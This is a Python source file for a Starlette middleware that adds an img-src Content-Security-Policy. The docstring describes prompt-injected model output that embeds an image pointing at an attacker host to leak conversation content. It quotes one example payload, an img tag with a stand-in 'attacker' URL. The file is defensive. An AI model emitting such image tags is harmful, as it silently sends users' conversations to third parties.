"""Content-Security-Policy that keeps images on known origins.

An image is fetched as soon as a page opens. Model output is shown in many
places (chat, discussions, reports, previews rendered in the browser with
DOMPurify), so a prompt-injected ``<img src="https://attacker/?d=...">`` would
send conversation content to another host without a click. The policy lists
only this origin, inline previews (``data:`` / ``blob:``) and the app's own
bucket, where avatars and attachments are served from by presigned redirects.

Only ``img-src`` is set: a script or style policy would break the inline
scripts and Alpine expressions the pages rely on.

A plain ASGI middleware (not ``BaseHTTPMiddleware``) so that SSE streams pass
through unbuffered.
"""

from typing import Optional

from starlette.datastructures import MutableHeaders
from starlette.types import ASGIApp, Message, Receive, Scope, Send

_HEADER = "Content-Security-Policy"


def image_source_policy(bucket_name: Optional[str], region: str) -> str:
    """The ``img-src`` policy for this deployment.

    Args:
        bucket_name: The app's S3 bucket (``None`` with local storage).
        region: Region of the bucket; presigned URLs use the virtual-hosted
            regional endpoint (``S3Service``).
    """
    sources = ["'self'", "data:", "blob:"]
    if bucket_name:
        sources.append(f"https://{bucket_name}.s3.{region}.amazonaws.com")
    return "img-src " + " ".join(sources)


class ImageSourcePolicyMiddleware:
    """Add the image-source policy to every HTTP response that has none."""

    def __init__(self, app: ASGIApp, policy: str) -> None:
        self.app = app
        self.policy = policy

    async def __call__(self, scope: Scope, receive: Receive, send: Send) -> None:
        if scope["type"] != "http":
            await self.app(scope, receive, send)
            return

        async def send_with_policy(message: Message) -> None:
            if message["type"] == "http.response.start":
                headers = MutableHeaders(scope=message)
                if _HEADER not in headers:
                    headers.append(_HEADER, self.policy)
            await send(message)

        await self.app(scope, receive, send_with_policy)
